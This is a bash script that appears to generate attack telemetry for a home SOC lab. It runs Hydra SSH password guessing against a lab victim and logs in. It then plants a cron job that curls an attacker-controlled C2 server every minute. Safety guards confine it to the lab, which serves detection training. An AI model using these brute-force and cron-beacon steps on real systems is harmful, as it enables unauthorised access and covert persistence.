#!/usr/bin/env bash
# Mini SOC, scenario 5: password guessing that ends in a login, then cron persistence with a
# beacon to the attacker (lab only).
#
# Runs on Kali as the normal kali user (no sudo needed). In order:
#   1. starts a tiny web server on 192.168.56.40:8080 that answers the beacon (the attacker's "C2");
#   2. Hydra makes 12 wrong password guesses for the account 'deploy' on aegis-victim (192.168.56.30);
#   3. you log in as 'deploy' and type the real password at ssh's own prompt, so it's never stored in a
#      file, the repo or the shell history. One non-interactive command adds a crontab line that runs
#      curl against Kali every minute (MITRE T1053.003 persistence, T1071.001 web-protocol C2);
#   4. it waits until the victim has checked in BEACONS times (or WAIT_SECONDS passed), then stops the
#      web server. Stop Kali right after: with Kali off, the victim's beacons can't leave (no ARP answer),
#      so they stay quiet until the cron job is removed in phase 2.
# Kali (192.168.56.40) is on the MISP list (test event 438), so every beacon is also "a lab host talking
# to a known-bad IP".
#
# Before anything is sent, five guards must pass, or nothing starts:
#   1. this machine is Kali
#   2. Kali's clock is synced to the lab time server (needed for time-to-detect)
#   3. Kali's NAT adapter (eth0) has no link, so nothing can leave the lab
#   4. the lab address 192.168.56.40 is on eth1 and port 8080 is free (the server listens there only)
#   5. 192.168.56.30 answers with aegis-victim's MAC address (ARP)
# The remote command checks the hostname again before it changes anything.
# All times are printed in UTC with milliseconds; the web server's own log is in UTC too.

set -uo pipefail

TARGET="192.168.56.30"
TARGET_MAC="08:00:27:63:54:bf"
LAB_IP="192.168.56.40"
PORT="8080"
USER_NAME="deploy"
BEACONS=2
WAIT_SECONDS=180
DIR="$HOME/scenario5/www"
utc() { date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }

# Guard 1: only on Kali.
[ "$(hostname)" = "kali" ] || { echo "STOP: this is $(hostname), not kali"; exit 1; }

# Guard 2: clock synced.
[ "$(timedatectl show -p NTPSynchronized --value)" = "yes" ] \
  || { echo "STOP: Kali's clock isn't synced yet. Wait a minute and run again."; exit 1; }

# Guard 3: NAT link down (a missing or unreadable carrier file counts as down).
carrier="$(cat /sys/class/net/eth0/carrier 2>/dev/null || echo 0)"
[ "$carrier" = "0" ] || { echo "STOP: eth0 (NAT) still has a link. Unplug it first."; exit 1; }

# Guard 4: the lab address is in place and the port is free.
ip -4 addr show eth1 | grep -q "inet $LAB_IP/" || { echo "STOP: $LAB_IP isn't on eth1"; exit 1; }
if ss -ltnH "( sport = :$PORT )" | grep -q .; then echo "STOP: port $PORT is already in use"; exit 1; fi

# Guard 5: the target is aegis-victim at layer 2.
ping -c 1 -W 1 "$TARGET" >/dev/null 2>&1 || true
ip neigh show "$TARGET" | grep -qi "lladdr $TARGET_MAC" \
  || { echo "STOP: $TARGET doesn't answer with $TARGET_MAC"; ip neigh show "$TARGET"; exit 1; }

command -v hydra >/dev/null || { echo "STOP: hydra isn't installed"; exit 1; }

echo "Guards passed: kali, clock synced, NAT link down, $LAB_IP:$PORT free, $TARGET is $TARGET_MAC"

# Private temp folder (password list, the web server's log, a throwaway known_hosts), removed on exit.
work="$(mktemp -d)"
srv=""
cleanup() { [ -n "$srv" ] && kill "$srv" 2>/dev/null; rm -rf "$work"; }
trap cleanup EXIT

# --- 1. The "C2" web server: a fresh folder with one file, 'beacon', that answers "noop". ---
rm -rf -- "$DIR" && mkdir -p -- "$DIR" || { echo "STOP: can't prepare $DIR"; exit 1; }
printf 'noop\n' > "$DIR/beacon"
LOG="$work/server.log"
# TZ=UTC: the server logs in UTC (Kali's display time zone is UTC-5). -u: each request at once.
TZ=UTC python3 -u -m http.server "$PORT" --bind "$LAB_IP" --directory "$DIR" > "$LOG" 2>&1 &
srv=$!
sleep 1
kill -0 "$srv" 2>/dev/null || { echo "STOP: the web server didn't start:"; cat "$LOG"; exit 1; }
echo "SERVER START (UTC): $(utc)   http://$LAB_IP:$PORT/beacon"

# --- 2. Password guessing: 12 wrong passwords for one account. ---
printf '%s\n' 123456 password deploy deploy123 admin qwerty letmein changeme \
  'P@ssw0rd' welcome 'Passw0rd!' ubuntu > "$work/passwords.txt"
echo "GUESSING START (UTC): $(utc)   12 passwords for '$USER_NAME'"
# -I: ignore an old restore file; -t 4: four parallel connections (Hydra's advice for SSH).
# If a guess ever works, Hydra prints it: the sed hides it, so the terminal and screenshots stay clean.
hydra -I -t 4 -l "$USER_NAME" -P "$work/passwords.txt" "ssh://$TARGET" 2>&1 \
  | sed -E 's/(password: ).*/\1(hidden)/'
hrc=${PIPESTATUS[0]}
echo "GUESSING END   (UTC): $(utc)   hydra exit code: $hrc"

# --- 3. The login that works, and the cron job. ---
echo
echo ">>> Now type the real password of '$USER_NAME' at ssh's prompt below (it isn't shown)."
echo "LOGIN START (UTC): $(utc)"
# The heredoc is the remote command (non-interactive, so it leaves no .bash_history).
# ssh reads the password from the terminal, not from the heredoc.
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password,keyboard-interactive \
    -o UserKnownHostsFile="$work/known_hosts" -o StrictHostKeyChecking=accept-new \
    -o ConnectTimeout=10 "$USER_NAME@$TARGET" 'bash -s' <<'REMOTE'
set -u
now() { date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }
[ "$(hostname)" = "aegis-victim" ] || { echo "  STOP: this is $(hostname), not aegis-victim"; exit 3; }
echo "  logged in on $(hostname) as $(id -un) (uid $(id -u)) at $(now)"
line='* * * * * curl -s -m 5 -o /dev/null "http://192.168.56.40:8080/beacon?h=$(hostname)"'
( crontab -l 2>/dev/null; echo "$line" ) | crontab - || { echo "  STOP: crontab failed"; exit 4; }
echo "  CRON PLANTED (UTC): $(now). The crontab now reads:"
crontab -l | sed 's/^/    /'
REMOTE
rc=$?
echo "LOGIN END   (UTC): $(utc)   ssh exit code: $rc"
[ "$rc" -eq 0 ] || { echo "STOP: the login or the cron step failed (see above). Nothing waits for beacons."; exit 1; }

# --- 4. Wait for the beacons. Cron runs at the start of each minute. ---
echo "Waiting for $BEACONS check-ins from $TARGET (at most $WAIT_SECONDS s)..."
seen=0
end=$((SECONDS + WAIT_SECONDS))
while [ "$SECONDS" -lt "$end" ] && [ "$seen" -lt "$BEACONS" ]; do
  n="$(grep -c "^${TARGET//./\\.} .*GET /beacon" "$LOG" || true)"
  while [ "$seen" -lt "$n" ]; do
    seen=$((seen + 1))
    echo "BEACON $seen seen (UTC $(utc)): $(grep "^${TARGET//./\\.} .*GET /beacon" "$LOG" | sed -n "${seen}p")"
  done
  sleep 1
done
kill "$srv" 2>/dev/null; wait "$srv" 2>/dev/null; srv=""
echo "SERVER END (UTC): $(utc)   check-ins seen: $seen of $BEACONS"
echo "Next: shut Kali down now (Stop-LabVM), so the victim's beacons go quiet."
